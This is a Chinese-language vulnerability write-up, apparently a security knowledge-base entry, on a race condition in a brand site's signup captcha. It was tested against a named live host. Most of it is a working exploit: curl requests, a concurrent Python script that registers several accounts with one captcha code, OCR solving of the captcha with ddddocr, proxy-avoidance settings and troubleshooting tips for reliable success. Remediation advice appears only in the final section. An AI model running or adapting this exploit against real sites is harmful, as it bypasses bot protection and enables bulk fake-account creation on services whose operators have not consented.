# MemberSite SignupV2 注册图形验证码「一次性」非原子 —— 一码并发换 N 个真实账号

## 0. 适用面与前置

- 目标：MemberSite 系品牌站（Next.js middleware 前置 + ASP.NET Core 风格 `/api/Site/*` 控制器，`x-site-id` 多站分发）。本族实测 `https://www.12bangkok.com`（`x-site-id: 101`）。
- 影响端点：
  - `POST /api/Site/GetNumberCaptcha`（`{"action":"signup"}` 取注册图形码）
  - `POST /api/Site/SignupV2`（注册）
- 零账号起步；需要 ddddocr 识别 4 位数字图形码。
- **必须直连**：`curl --noproxy '*'` / `requests trust_env=False` / 裸 TCP 通道。录制/改写型代理会让各档响应同形，直接产出假结论。
- 只用自控账号名（实测统一 `qa241c*` 前缀），不使用真实手机号/邮箱。

## 1. 取码：证明码不绑会话

```bash
curl -sS --noproxy '*' -D - -X POST "https://<brand-host>/api/Site/GetNumberCaptcha?cb=$(date +%s%N)" \
  -H 'Content-Type: application/json' \
  -H 'x-site-id: 101' \
  -H 'Origin: https://<brand-host>' \
  -d '{"action":"signup"}'
```

实测回显：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{"data":{"seconds":180,"picture":"<PNG base64>"},"errorCode":0}
```

- `set-cookie` **恒为 null** —— 码不绑任何会话句柄，任何一条连接都能提交它（并发复用的前提之一）。
- 把 `picture` base64 解码成 png 后 ddddocr 识别，本例（图 6803B）识别结果 = **9653**。
- 有效期 `seconds: 180`，并发窗口要留足预热时间。

## 2. 决定性阳性：同一码并发 5 发 → 5/5 全部注册成功

前置：5 条**独立** Session，每条先发 1 发 `POST /api/Site/GetIpCountry` 预热 TLS（不预热会出现 SSLError，见第 6 节），然后 `threading.Barrier(5)` 同刻放行。

请求形状（5 发仅 `userName` 与 `cb` 不同，码相同）：

```http
POST /api/Site/SignupV2?cb=<每发唯一随机串> HTTP/1.1
Host: <brand-host>
Content-Type: application/json
x-site-id: 101
Origin: https://<brand-host>

{"userName":"qa241c<随机8位>","userpwd":"<base64(自定口令)>","areaCode":"+66","captchaType":0,"reCaptchaToken":"9653"}
```

实测 5 发逐条结果：

| i | userName | HTTP | 长度 | errorCode | Set-Cookie |
|---|---|---|---|---|---|
| 0 | qa241cgyebz8213 | 200 | 142B | 0 | 有 |
| 1 | qa241cjssgb9742 | 200 | 142B | 0 | 有 |
| 2 | qa241cfxaff8002 | 200 | 142B | 0 | 有 |
| 3 | qa241cexygf2015 | 200 | 142B | 0 | 有 |
| 4 | qa241cneqpj1762 | 200 | 142B | 0 | 有 |

`success_registrations = 5 / 5`，dt 0.67~0.90s。

⇒ 一个码换出 **5 个真实账号 + 5 套完整 `.EA` 会话**，「一次性」失效。

参考实现（按实测请求形状重写，**不是**原始脚本）：

```python
import base64, json, random, string, threading, requests

HOST = "https://<brand-host>"; SITE = "101"

def rand(n=10):
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))

def sess():
    s = requests.Session()
    s.trust_env = False                       # 强制直连
    s.headers.update({"Content-Type": "application/json", "x-site-id": SITE,
                      "Origin": HOST, "User-Agent": "<浏览器UA>"})
    s.post(f"{HOST}/api/Site/GetIpCountry?cb={rand()}", json={})   # 预热 TLS，必须
    return s

code = "9653"
ss  = [sess() for _ in range(5)]
bar = threading.Barrier(5); out = [None] * 5

def worker(i):
    bar.wait()                                 # 同刻起跑
    out[i] = ss[i].post(
        f"{HOST}/api/Site/SignupV2?cb={rand()}",
        json={"userName": f"qa241c{rand(8)}",
              "userpwd": base64.b64encode(b"<自定口令>").decode(),
              "areaCode": "+66", "captchaType": 0, "reCaptchaToken": code},
        timeout=20)

ts = [threading.Thread(target=worker, args=(i,)) for i in range(5)]
[t.start() for t in ts]; [t.join() for t in ts]
print([(r.status_code, len(r.content), json.loads(r.text).get("errorCode"),
        bool(r.headers.get("set-cookie"))) for r in out])
```

## 3. 决定性对照：同码串行 4 发 → 仅 1 发成功

同一码、4 个全新 userName、串行（每发 ≥1.5s）：

- 第 1 发：`errorCode 0`（注册成功）
- 其余 3 发：`errorCode 1112`（验证码 mismatch）

这一组是**证明服务端本意是「一码一用」**的关键：
「检查 → 校验 → 消费」被拆成非原子多步，并发时 5 条连接同时通过了检查，都能拿到「未使用」的判定，于是同一码被消费 5 次。
没有这一组对照，并发全成功会被误读成「这个码本来就能重复用」。

## 4. 判据速记

| 观测 | 结论 |
|---|---|
| 同一码并发 N 发 → N 发全 `errorCode 0` + `Set-Cookie` 有 | 一次性消费**非原子**，本条成立 |
| 同一码并发只有 1 发成功、其余 `1112` | 消费是原子的，本条不成立 |
| 同一码串行多发也全部成功 | 码根本不是一次性的（另一种更严重缺陷，需改述结论） |
| `GetNumberCaptcha` 的 `Set-Cookie` 非空 / 码与会话强绑定 | 并发复用前提不成立，换路径 |
| 控制组 `GetIpCountry` 非 `errorCode 0` | 信道/边缘异常，全部结论作废 |

## 5. 影响与边界

- 已证实：注册图形码的一次性承诺在并发下失效，单码可换 N 个账号（N = 并发上限），且每个账号都拿到完整会话。
- 配合 ddddocr 对 4 位数字码的稳定识别，等于**注册面无有效人机门槛**，可批量造号。
- 未测试：造号后能否触发业务侧收益（优惠、试用额度等）——本条只到「批量注册成立」为止，不要扩写成「可套利」。
- 与同站登录侧是**不同端点、不同缺陷**：`/api/Site/SignInV2` 的失败计数枚举/锁定（kb#28902）与锁定阈值竞态（kb#29141）均不涉及本注册码。

## 6. 常见误判与失败原因

1. **未预热 TLS**：首轮会出现 SSLError（实测同任务曾 5/8 失败）。这些请求根本没到服务端、也没消费码，会让结果看起来像「只有 1 发成功」→ 假阴性。先 `GetIpCountry` 建连再并发。
2. **复用同一个 Session 串行提交**：只会看到 `1112`，误判「防护很好」。必须多条独立 Session + barrier。
3. **漏 `x-site-id` / `Origin` / 每发唯一 `cb`**：可能走不到控制器，或被边缘缓存/回放污染。
4. **OCR 错**：先确认识别结果单发能注册成功，再做并发；错码会污染全部结论。
5. **把 `1112` 当网络错误**：它是验证码 mismatch 的业务码，说明码已被消费或本身不对。
6. **`226B` 陷阱（同族接口）**：不要只按响应长度判档，必须解析 `errorCode`。

## 7. 修复建议

把「查码 → 校验 → 标记已用」压成一条原子操作：

```sql
UPDATE captcha SET used = 1 WHERE code = ? AND used = 0;   -- 判受影响行数，=0 即已用过
```

或 Redis `SET key value NX EX 180` / `SETNX` + `DEL`。
禁止「先 SELECT 查是否用过，再 UPDATE 标记」这种两步写法——并发下必然被穿透。
另外注册频次、同 IP/设备建号数量应服务端强制，不能只靠图形码。